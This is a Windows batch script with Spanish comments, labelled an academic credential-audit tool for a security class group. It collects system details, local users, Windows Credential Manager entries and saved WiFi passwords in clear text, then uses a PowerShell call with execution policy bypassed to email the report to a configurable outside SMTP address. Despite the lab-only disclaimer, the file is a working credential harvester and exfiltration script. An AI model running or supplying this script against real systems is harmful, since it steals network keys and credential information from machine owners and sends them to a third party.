@echo off
:: =======================================================
:: HERRAMIENTA ACADEMICA - GRUPO 8 SEGURIDAD INFORMATICA
:: Propósito: Demostración de auditoría de credenciales
:: SOLO PARA USO EN LABORATORIO CON AUTORIZACIÓN EXPLÍCITA
:: =======================================================

setlocal enabledelayedexpansion

:: --- CONFIGURACIÓN SMTP (modificar antes de usar) ---
set SMTP_TO=destinatario@ejemplo.com
set SMTP_FROM=auditoria_lab@ejemplo.com
set SMTP_SERVER=smtp.ejemplo.com
set SMTP_PORT=587

:: --- Crear archivo temporal de recopilación ---
set OUTFILE=%TEMP%\auditoria_sistema.txt

echo ================================================ > "%OUTFILE%"
echo REPORTE DE AUDITORIA - GRUPO 8 >> "%OUTFILE%"
echo Fecha: %DATE% %TIME% >> "%OUTFILE%"
echo ================================================ >> "%OUTFILE%"
echo. >> "%OUTFILE%"

:: --- 1. Información básica del sistema ---
echo [1] INFORMACION DEL SISTEMA >> "%OUTFILE%"
echo Hostname: %COMPUTERNAME% >> "%OUTFILE%"
echo Usuario actual: %USERNAME% >> "%OUTFILE%"
echo Dominio: %USERDOMAIN% >> "%OUTFILE%"
systeminfo | findstr /C:"OS Name" /C:"OS Version" >> "%OUTFILE%" 2>nul
echo. >> "%OUTFILE%"

:: --- 2. Usuarios locales del sistema ---
echo [2] USUARIOS LOCALES >> "%OUTFILE%"
net user >> "%OUTFILE%" 2>nul
echo. >> "%OUTFILE%"

:: --- 3. Credenciales del Administrador de Credenciales de Windows ---
echo [3] CREDENCIALES ALMACENADAS (Windows Credential Manager) >> "%OUTFILE%"
cmdkey /list >> "%OUTFILE%" 2>nul
echo. >> "%OUTFILE%"

:: --- 4. Redes WiFi guardadas y contraseñas ---
echo [4] REDES WIFI GUARDADAS >> "%OUTFILE%"
for /f "tokens=2 delims=:" %%a in ('netsh wlan show profiles ^| findstr /i "All User Profile"') do (
    set SSID=%%a
    set SSID=!SSID:~1!
    echo Red: !SSID! >> "%OUTFILE%"
    netsh wlan show profile name="!SSID!" key=clear 2>nul | findstr /i "Key Content" >> "%OUTFILE%"
)
echo. >> "%OUTFILE%"

:: --- 5. Conexiones de red activas ---
echo [5] CONEXIONES DE RED ACTIVAS >> "%OUTFILE%"
netstat -an | findstr ESTABLISHED >> "%OUTFILE%" 2>nul
echo. >> "%OUTFILE%"

:: --- 6. Envío por SMTP usando PowerShell ---
echo. >> "%OUTFILE%"
echo [INFO] Enviando reporte por SMTP... >> "%OUTFILE%"

:: Leer contenido del archivo para el cuerpo del email
set BODY=
for /f "delims=" %%i in (%OUTFILE%) do set BODY=!BODY!%%i\n

:: Script PowerShell para enviar el email
powershell -NoProfile -ExecutionPolicy Bypass -Command ^
"$smtp = New-Object System.Net.Mail.SmtpClient('%SMTP_SERVER%', %SMTP_PORT%); ^
$smtp.EnableSsl = $true; ^
$smtp.Credentials = New-Object System.Net.NetworkCredential('%SMTP_FROM%', 'TU_PASSWORD_AQUI'); ^
$msg = New-Object System.Net.Mail.MailMessage('%SMTP_FROM%', '%SMTP_TO%'); ^
$msg.Subject = 'Auditoria Seguridad - Grupo 8 - %COMPUTERNAME%'; ^
$msg.Body = (Get-Content -Path '%OUTFILE%' -Raw); ^
$smtp.Send($msg); ^
Write-Host 'Email enviado correctamente'"

echo.
echo [OK] Auditoria completada. Revisa %OUTFILE% para ver el reporte local.
echo [OK] Si configuraste SMTP correctamente, el reporte fue enviado al destinatario.
pause
